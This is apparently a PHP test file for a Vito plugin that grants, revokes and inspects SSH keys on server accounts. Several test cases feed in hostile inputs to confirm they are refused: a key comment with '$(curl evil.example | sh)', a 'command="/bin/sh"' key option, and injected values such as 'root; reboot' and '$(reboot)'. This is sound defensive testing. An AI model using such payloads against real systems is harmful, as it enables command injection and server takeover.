<?php

use App\Models\Server;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Access\Manager;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Access\Refused;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Access\VitoKeys;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Database\SchemaManager;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Jobs\RunOperationJob;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Models\AccessKey;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Models\Event;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Models\Grant;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Models\Inspection;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Models\Operation;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Plugin;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Remote\Operator;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Remote\Runner;
use App\Vito\Plugins\Wrklst\VitoSshAccess\Support\Overview;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Cache;
use Illuminate\Support\Facades\Queue;
use Illuminate\Support\Facades\Schema;
use Tests\TestCase;

require_once __DIR__.'/../fixtures.php';

uses(TestCase::class, RefreshDatabase::class);

beforeEach(function (): void {
    SchemaManager::forget();
    $plugin = new Plugin;
    $plugin->install();
    $plugin->boot();

    // Stands in for the servers: the scripts run here, against a directory per account. The queue of the tests
    // runs a job the moment it is queued, so what is asked for is done when the call returns.
    $this->remote = new SshaLocalRunner(sshaTemporaryDirectory());
    app()->instance(Runner::class, $this->remote);

    $this->server->update(['name' => 'web-one']);
    $this->site->update(['user' => 'shop']);
    $this->manager = app(Manager::class);
    $this->alice = $this->manager->addKey($this->user, 'alice', sshaKey('alice', 'alice@laptop'));
    $this->vitoKey = $this->server->sshKey()['public_key'];
});

afterEach(function (): void {
    sshaRemoveDirectory($this->remote->root);
});

test('the plugin keeps its own tables and leaves the ones of vito alone', function (): void {
    foreach ([SchemaManager::KEYS, SchemaManager::GRANTS, SchemaManager::OPERATIONS, SchemaManager::INSPECTIONS, SchemaManager::EVENTS] as $table) {
        expect(Schema::hasTable($table))->toBeTrue();
    }

    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');

    expect($this->server->sshKeys()->count())->toBe(0);

    (new Plugin)->uninstall();
    expect(Schema::hasTable(SchemaManager::GRANTS))->toBeTrue();

    config(['ssh-access.drop_tables_on_uninstall' => true]);
    (new Plugin)->uninstall();
    expect(Schema::hasTable(SchemaManager::GRANTS))->toBeFalse()->and(Schema::hasTable(SchemaManager::EVENTS))->toBeFalse();
});

test('one key granted to two linux users of one server is two rows, each with its own user, and each account has the key', function (): void {
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $this->manager->grant($this->user, $this->alice, $this->server, 'root');

    $grants = Grant::query()->where('server_id', $this->server->id)->orderBy('id')->get();

    // What Vito's own table gets wrong: there the second deployment renames the first.
    expect($grants)->toHaveCount(2)
        ->and($grants->pluck('linux_user')->all())->toBe(['shop', 'root'])
        ->and($grants->pluck('status')->all())->toBe([Grant::ACTIVE, Grant::ACTIVE])
        ->and($grants[0]->confirmed_at)->not->toBeNull()
        ->and($this->remote->content($this->server, 'shop'))->toBe(sshaKey('alice', 'alice@laptop')."\n")
        ->and($this->remote->content($this->server, 'root'))->toBe(sshaKey('alice', 'alice@laptop')."\n")
        ->and($this->remote->content($this->server, 'vito'))->toBeNull()
        // Each script ran as the account it was about, and is in the logs of the server in Vito.
        ->and(array_column($this->remote->calls, 'user'))->toBe(['shop', 'root'])
        ->and(array_column($this->remote->calls, 'log'))->toBe(['ssh-access-grant', 'ssh-access-grant']);
});

test('revoking one grant takes the key out of that account only and leaves the other grant as it is', function (): void {
    $this->remote->put($this->server, 'shop', sshaKey('bob', 'bob@desk')."\n");
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $this->manager->grant($this->user, $this->alice, $this->server, 'root');

    $operation = $this->manager->revoke($this->user, Grant::query()->where('linux_user', 'shop')->firstOrFail());

    $left = Grant::query()->get();

    expect($operation->refresh()->status)->toBe(Operation::DONE)
        ->and($operation->result)->toBe('The key was taken out of the account.')
        ->and($left)->toHaveCount(1)
        ->and($left[0]->linux_user)->toBe('root')
        ->and($left[0]->status)->toBe(Grant::ACTIVE)
        ->and($this->remote->content($this->server, 'shop'))->toBe(sshaKey('bob', 'bob@desk')."\n")
        ->and($this->remote->content($this->server, 'root'))->toBe(sshaKey('alice', 'alice@laptop')."\n");
});

test('the same key on two servers is granted and revoked per server', function (): void {
    $second = Server::factory()->create(['user_id' => $this->user->id, 'project_id' => $this->server->project_id, 'name' => 'web-two']);

    $this->manager->grant($this->user, $this->alice, $this->server, 'vito');
    $this->manager->grant($this->user, $this->alice, $second, 'vito');
    $this->manager->revoke($this->user, Grant::query()->where('server_id', $this->server->id)->firstOrFail());

    expect(Grant::query()->pluck('server_id')->all())->toBe([$second->id])
        ->and($this->remote->content($this->server, 'vito'))->toBe('')
        ->and($this->remote->content($second, 'vito'))->toBe(sshaKey('alice', 'alice@laptop')."\n");
});

test('granting twice does not make a second row or a second line', function (): void {
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $again = $this->manager->grant($this->user, $this->alice, $this->server, 'shop');

    expect(Grant::query()->count())->toBe(1)
        ->and($again->refresh()->result)->toBe('The key was in the account already.')
        ->and($this->remote->content($this->server, 'shop'))->toBe(sshaKey('alice', 'alice@laptop')."\n");
});

test('a key that is no key and a key that is there already are refused', function (string $name, string $key): void {
    expect(fn () => $this->manager->addKey($this->user, $name, $key))->toThrow(Refused::class)
        ->and(AccessKey::query()->count())->toBe(1);
})->with([
    'shell in the comment' => ['mallory', 'ssh-ed25519 '.sshaMaterial('mallory').' $(curl evil.example | sh)'],
    'two lines' => ['mallory', sshaKey('mallory')."\n".sshaKey('second')],
    'options' => ['mallory', 'command="/bin/sh" '.sshaKey('mallory')],
    'no key at all' => ['mallory', "'; reboot; '"],
    'the key of alice again' => ['alice again', sshaKey('alice', 'under another comment')],
    'no name' => ['  ', sshaKey('mallory')],
    'a name with a line break' => ["mallory\nroot", sshaKey('mallory')],
]);

test('a linux user vito does not know on the server is refused before anything is written down', function (string $user): void {
    expect(fn () => $this->manager->grant($this->user, $this->alice, $this->server, $user))->toThrow(Refused::class)
        ->and(Grant::query()->count())->toBe(0)
        ->and(Operation::query()->count())->toBe(0)
        ->and($this->remote->calls)->toBe([]);
})->with([['postgres'], ['root; reboot'], ['$(reboot)'], ["shop\nroot"], ['../root'], [''], ['ROOT']]);

test('a user name in vito that is no name of a linux user is not passed on either', function (): void {
    // Vito's tables say what the accounts of a server are. What they say is still checked.
    $this->site->update(['user' => 'shop; reboot']);

    expect($this->server->getSshUsers())->toContain('shop; reboot')
        ->and(fn () => $this->manager->grant($this->user, $this->alice, $this->server, 'shop; reboot'))->toThrow(Refused::class);

    $this->manager->inspect($this->user, $this->server);

    expect(array_column($this->remote->calls, 'user'))->toBe(['root', 'vito'])
        ->and(array_keys(Inspection::query()->firstOrFail()->accounts))->toBe(['root', 'vito']);
});

test('a row of a key that was changed behind the plugin does not get its text onto a server', function (): void {
    $grantOperation = null;
    Queue::fake();
    $grantOperation = $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    AccessKey::query()->whereKey($this->alice->id)->update(['comment' => '$(touch /tmp/owned)"; reboot #']);

    (new RunOperationJob($grantOperation->id))->handle(app(Operator::class));

    expect($grantOperation->refresh()->status)->toBe(Operation::FAILED)
        ->and(Grant::query()->firstOrFail()->status)->toBe(Grant::FAILED)
        ->and($this->remote->calls)->toBe([]);
});

test('the key vito itself logs in with is never granted, revoked or removed', function (): void {
    $vito = $this->manager->addKey($this->user, 'looks harmless', $this->vitoKey);
    $this->remote->put($this->server, 'root', $this->vitoKey."\n");

    expect(VitoKeys::isOwn($this->server, $vito->material))->toBeTrue()
        ->and(fn () => $this->manager->grant($this->user, $vito, $this->server, 'root'))->toThrow(Refused::class);

    $this->manager->inspect($this->user, $this->server);
    expect(fn () => $this->manager->remove($this->user, $vito, $this->server, 'root'))->toThrow(Refused::class);

    // Even with rows that say otherwise, put there behind the plugin, the operations do not touch it.
    $grant = Grant::query()->create(['key_id' => $vito->id, 'server_id' => $this->server->id, 'linux_user' => 'root', 'status' => Grant::ACTIVE]);
    expect(fn () => $this->manager->revoke($this->user, $grant->load('key', 'server')))->toThrow(Refused::class);

    $before = count($this->remote->calls);

    foreach ([Operation::REVOKE, Operation::REMOVE, Operation::GRANT] as $type) {
        $type === Operation::REMOVE && $grant->delete();
        $operation = Operation::query()->create(['server_id' => $this->server->id, 'type' => $type, 'grant_id' => $type === Operation::REVOKE ? $grant->id : null, 'key_id' => $vito->id, 'linux_user' => 'root', 'status' => Operation::RUNNING]);
        $type === Operation::GRANT && $operation->update(['grant_id' => Grant::query()->create(['key_id' => $vito->id, 'server_id' => $this->server->id, 'linux_user' => 'root'])->id]);

        app(Operator::class)->run($operation);

        expect($operation->refresh()->status)->toBe(Operation::FAILED)
            ->and($operation->result)->toContain('key Vito itself logs in');
    }

    expect($this->remote->calls)->toHaveCount($before)
        ->and($this->remote->content($this->server, 'root'))->toBe($this->vitoKey."\n");
});

test('an inspection tells for every account which keys have a grant, which are known without one, which are unknown and which is vito\'s', function (): void {
    $bob = $this->manager->addKey($this->user, 'bob', sshaKey('bob'));
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $this->remote->put($this->server, 'root', implode("\n", [
        '# managed by hand',
        $this->vitoKey,
        // What Vito's bug leaves behind: a key it deployed to root and then listed under another user.
        sshaKey('alice', 'alice@laptop'),
        'from="198.51.100.7" '.sshaKey('stranger', 'who is this'),
        '',
    ]));
    $this->remote->put($this->server, 'shop', $this->remote->content($this->server, 'shop').sshaKey('bob', 'bob@desk')."\n");

    $operation = $this->manager->inspect($this->user, $this->server);
    $accounts = collect(Overview::inspection($this->server, Inspection::query()->firstOrFail()))->keyBy('user');

    expect($operation->refresh()->status)->toBe(Operation::DONE)
        ->and($operation->result)->toBe('5 keys in 3 accounts.')
        ->and($accounts->keys()->all())->toBe(['root', 'vito', 'shop'])
        ->and(array_column($accounts['root']['keys'], 'kind'))->toBe([Overview::VITO, Overview::LEFTOVER, Overview::UNKNOWN])
        ->and($accounts['root']['keys'][0]['key'])->toBeNull()
        ->and($accounts['root']['keys'][1]['key']->id)->toBe($this->alice->id)
        ->and($accounts['root']['keys'][2]['comment'])->toBe('who is this')
        ->and($accounts['root']['keys'][2]['options'])->toBe('from="198.51.100.7"')
        ->and($accounts['vito']['state'])->toBe(Inspection::MISSING)
        ->and(array_column($accounts['shop']['keys'], 'kind'))->toBe([Overview::GRANTED, Overview::LEFTOVER])
        ->and($accounts['shop']['keys'][1]['key']->id)->toBe($bob->id)
        // Reading is not written to the logs of the server, and changes nothing.
        ->and(array_unique(array_column(array_slice($this->remote->calls, 1), 'log')))->toBe([''])
        ->and($this->remote->content($this->server, 'root'))->toContain('# managed by hand');
});

test('a leftover is taken over as a grant without changing the account, or removed from exactly that account', function (): void {
    $this->remote->put($this->server, 'root', $this->vitoKey."\n".'from="198.51.100.7" '.sshaKey('alice', 'by hand')."\n");
    $this->remote->put($this->server, 'shop', sshaKey('alice', 'by hand')."\n".sshaKey('bob')."\n");
    $this->manager->inspect($this->user, $this->server);

    $adopt = $this->manager->grant($this->user, $this->alice, $this->server, 'root', adopt: true);

    expect($adopt->refresh()->result)->toBe('The key was in the account already.')
        ->and(Grant::query()->where('linux_user', 'root')->firstOrFail()->status)->toBe(Grant::ACTIVE)
        ->and($this->remote->content($this->server, 'root'))->toBe($this->vitoKey."\n".'from="198.51.100.7" '.sshaKey('alice', 'by hand')."\n");

    $remove = $this->manager->remove($this->user, $this->alice, $this->server, 'shop');
    $accounts = collect(Overview::inspection($this->server, Inspection::query()->firstOrFail()))->keyBy('user');

    expect($remove->refresh()->status)->toBe(Operation::DONE)
        ->and($this->remote->content($this->server, 'shop'))->toBe(sshaKey('bob')."\n")
        ->and($this->remote->content($this->server, 'root'))->toContain(sshaMaterial('alice'))
        ->and(Grant::query()->count())->toBe(1)
        // What was read before no longer lists the key that the server confirmed is gone.
        ->and(array_column($accounts['shop']['keys'], 'kind'))->toBe([Overview::UNKNOWN])
        ->and(array_column($accounts['root']['keys'], 'kind'))->toBe([Overview::VITO, Overview::GRANTED]);
});

test('only a key that an inspection found without a grant can be removed', function (): void {
    $this->remote->put($this->server, 'shop', sshaKey('alice')."\n");

    // Not inspected yet.
    expect(fn () => $this->manager->remove($this->user, $this->alice, $this->server, 'shop'))->toThrow(Refused::class);

    $this->manager->inspect($this->user, $this->server);

    // Not found in that account.
    expect(fn () => $this->manager->remove($this->user, $this->alice, $this->server, 'root'))->toThrow(Refused::class);

    // A grant is revoked, not removed.
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop', adopt: true);
    expect(fn () => $this->manager->remove($this->user, $this->alice, $this->server, 'shop'))->toThrow(Refused::class)
        ->and($this->remote->content($this->server, 'shop'))->toBe(sshaKey('alice')."\n");
});

test('an unknown key can be given a name from what the inspection read, and nothing from the request', function (): void {
    $this->remote->put($this->server, 'root', $this->vitoKey."\n".sshaKey('stranger', '$(reboot) <b>')."\n");
    $this->manager->inspect($this->user, $this->server);
    $found = Inspection::query()->firstOrFail()->accounts['root']['keys'];

    $key = $this->manager->nameFound($this->user, $this->server, 'root', $found[1]['fingerprint'], 'carol');

    expect($key->material)->toBe(sshaMaterial('stranger'))
        // The comment on the server is free text and stays there.
        ->and($key->comment)->toBe('')
        ->and(fn () => $this->manager->nameFound($this->user, $this->server, 'root', 'SHA256:nothing', 'dave'))->toThrow(Refused::class)
        ->and(fn () => $this->manager->nameFound($this->user, $this->server, 'root', $found[0]['fingerprint'], 'vito'))->toThrow(Refused::class);
});

test('a grant whose key somebody took out on the server is shown as missing', function (): void {
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $this->remote->put($this->server, 'shop', '');
    $this->travel(1)->minutes();
    $this->manager->inspect($this->user, $this->server);

    $accounts = collect(Overview::inspection($this->server, Inspection::query()->firstOrFail()))->keyBy('user');

    expect($accounts['shop']['keys'])->toBe([])
        ->and($accounts['shop']['missing'])->toHaveCount(1)
        ->and($accounts['shop']['missing'][0]->key_id)->toBe($this->alice->id);
});

test('a server that cannot be reached leaves a failed grant with the reason, which can be tried again', function (): void {
    $this->remote->unreachable = true;
    $operation = $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $grant = Grant::query()->firstOrFail();

    expect($operation->refresh()->status)->toBe(Operation::FAILED)
        ->and($grant->status)->toBe(Grant::FAILED)
        ->and($grant->last_error)->toContain('could not be reached');

    $this->remote->unreachable = false;
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');

    expect($grant->refresh()->status)->toBe(Grant::ACTIVE)
        ->and($grant->last_error)->toBeNull()
        ->and(Grant::query()->count())->toBe(1);
});

test('a revoke that fails keeps the grant, as removing and with the reason: the key may still be there', function (): void {
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $this->remote->unreachable = true;

    $operation = $this->manager->revoke($this->user, Grant::query()->firstOrFail());
    $grant = Grant::query()->firstOrFail();

    expect($operation->refresh()->status)->toBe(Operation::FAILED)
        ->and($grant->status)->toBe(Grant::REMOVING)
        ->and($grant->last_error)->toContain('could not be reached')
        ->and(Overview::access($grant, missing: false, busy: false))->toMatchArray(['tone' => 'bad', 'label' => 'could not be removed', 'remove' => true])
        ->and($this->remote->content($this->server, 'shop'))->toContain(sshaMaterial('alice'));

    $this->remote->unreachable = false;
    $this->manager->revoke($this->user, $grant->load('key', 'server'));

    expect(Grant::query()->count())->toBe(0)
        ->and($this->remote->content($this->server, 'shop'))->toBe('');
});

test('a grant for an account that is gone from vito and from the server can be revoked', function (): void {
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $this->site->update(['user' => null]);
    $this->remote->gone = ['shop'];

    $operation = $this->manager->revoke($this->user, Grant::query()->firstOrFail());

    expect($operation->refresh()->status)->toBe(Operation::DONE)
        ->and($operation->result)->toContain('no longer exists on the server')
        ->and(Grant::query()->count())->toBe(0);

    // Gone from Vito but still on the server: the key is taken out as usual.
    $this->site->update(['user' => 'shop']);
    $this->remote->gone = [];
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $this->site->update(['user' => null]);
    $this->manager->revoke($this->user, Grant::query()->firstOrFail());

    expect(Grant::query()->count())->toBe(0)
        ->and($this->remote->content($this->server, 'shop'))->toBe('');
});

test('a key with access left anywhere cannot be deleted', function (): void {
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');

    expect(fn () => $this->manager->deleteKey($this->user, $this->alice))->toThrow(Refused::class);

    $this->manager->revoke($this->user, Grant::query()->firstOrFail());
    $this->manager->deleteKey($this->user, $this->alice);

    expect(AccessKey::query()->count())->toBe(0);
});

test('the grants of a server that was deleted in vito go with it, noted in the trail', function (): void {
    $second = Server::factory()->create(['user_id' => $this->user->id, 'project_id' => $this->server->project_id, 'name' => 'web-two']);
    $this->manager->grant($this->user, $this->alice, $second, 'root');
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $second->delete();

    expect(fn () => $this->manager->deleteKey($this->user, $this->alice))->toThrow(Refused::class);

    $this->manager->forgetDeletedServers();

    expect(Grant::query()->pluck('server_id')->all())->toBe([$this->server->id])
        ->and(Event::query()->where('action', 'grant.forgotten')->firstOrFail()->key_name)->toBe('alice');
});

test('operations of one server run strictly one after the other, in the order they were asked for', function (): void {
    Queue::fake();
    $second = Server::factory()->create(['user_id' => $this->user->id, 'project_id' => $this->server->project_id, 'name' => 'web-two']);

    $grant = $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $revoke = $this->manager->revoke($this->user, Grant::query()->firstOrFail());
    $elsewhere = $this->manager->grant($this->user, $this->alice, $second, 'vito');

    Queue::assertPushed(RunOperationJob::class, 3);
    Queue::assertPushed(RunOperationJob::class, fn (RunOperationJob $job): bool => $job->queue === 'ssh');

    // A worker picks the revoke up first. It goes back into the queue without touching the server.
    $job = (new RunOperationJob($revoke->id))->withFakeQueueInteractions();
    $job->handle(app(Operator::class));
    $job->assertReleased();

    expect($revoke->refresh()->status)->toBe(Operation::QUEUED)
        ->and($this->remote->calls)->toBe([]);

    // Another server does not wait for this one.
    (new RunOperationJob($elsewhere->id))->withFakeQueueInteractions()->handle(app(Operator::class));
    expect($elsewhere->refresh()->status)->toBe(Operation::DONE);

    // While something holds the server, also the first in line waits.
    $lock = Cache::lock("ssh-access:server:{$this->server->id}", 60);
    $lock->get();
    $job = (new RunOperationJob($grant->id))->withFakeQueueInteractions();
    $job->handle(app(Operator::class));
    $job->assertReleased();
    expect($grant->refresh()->status)->toBe(Operation::QUEUED);
    $lock->release();

    $job = (new RunOperationJob($grant->id))->withFakeQueueInteractions();
    $job->handle(app(Operator::class));
    $job->assertNotReleased();

    // The grant was revoked while it waited: its key does not go to the server first.
    expect($grant->refresh()->status)->toBe(Operation::DONE)
        ->and($grant->result)->toContain('revoked before the key went to the server')
        ->and(Grant::query()->where('server_id', $this->server->id)->firstOrFail()->status)->toBe(Grant::REMOVING);

    (new RunOperationJob($revoke->id))->withFakeQueueInteractions()->handle(app(Operator::class));

    expect($revoke->refresh()->status)->toBe(Operation::DONE)
        ->and(Grant::query()->where('server_id', $this->server->id)->count())->toBe(0)
        ->and($this->remote->content($this->server, 'shop'))->toBeNull()
        // A job that comes a second time does nothing.
        ->and((new RunOperationJob($revoke->id))->handle(app(Operator::class)))->toBeNull()
        ->and(array_column($this->remote->calls, 'server'))->toBe([$second->id, $this->server->id]);
});

test('an operation whose worker died does not hold up the server for good, and counts as failed', function (): void {
    Queue::fake();
    $lost = $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $lost->update(['status' => Operation::RUNNING, 'started_at' => now()->subHour()]);
    $next = $this->manager->inspect($this->user, $this->server);

    expect($lost->refresh()->isOpen())->toBeFalse()->and($lost->shownStatus())->toBe(Operation::FAILED);

    (new RunOperationJob($next->id))->withFakeQueueInteractions()->handle(app(Operator::class));
    expect($next->refresh()->status)->toBe(Operation::DONE);

    // What the queue does with a job that failed for good.
    $failed = $this->manager->grant($this->user, $this->alice, $this->server, 'root');
    (new RunOperationJob($failed->id))->failed();

    expect($failed->refresh()->status)->toBe(Operation::FAILED)
        ->and(Grant::query()->where('linux_user', 'root')->firstOrFail()->status)->toBe(Grant::FAILED);
});

test('the audit trail tells who asked for what and how it ended, and outlives the key', function (): void {
    $this->manager->grant($this->user, $this->alice, $this->server, 'shop');
    $this->manager->revoke($this->user, Grant::query()->firstOrFail());
    $this->manager->deleteKey($this->user, $this->alice);

    $events = Event::query()->orderBy('id')->get();

    expect($events->pluck('action')->all())->toBe(['key.added', 'grant.requested', 'grant.active', 'revoke.requested', 'revoke.done', 'key.deleted'])
        ->and($events->pluck('user_name')->unique()->all())->toBe([$this->user->name])
        ->and($events->pluck('key_name')->unique()->all())->toBe(['alice'])
        ->and($events->pluck('fingerprint')->unique()->all())->toBe([$this->alice->fingerprint])
        ->and($events[1]->server_name)->toBe('web-one')
        ->and($events[1]->linux_user)->toBe('shop')
        ->and($events[1]->project_id)->toBe($this->server->project_id)
        ->and($events[2]->detail)->toBe('The key was added to the account.')
        ->and($events[4]->detail)->toBe('The key was taken out of the account.')
        ->and($events[0]->created_at)->not->toBeNull();
});
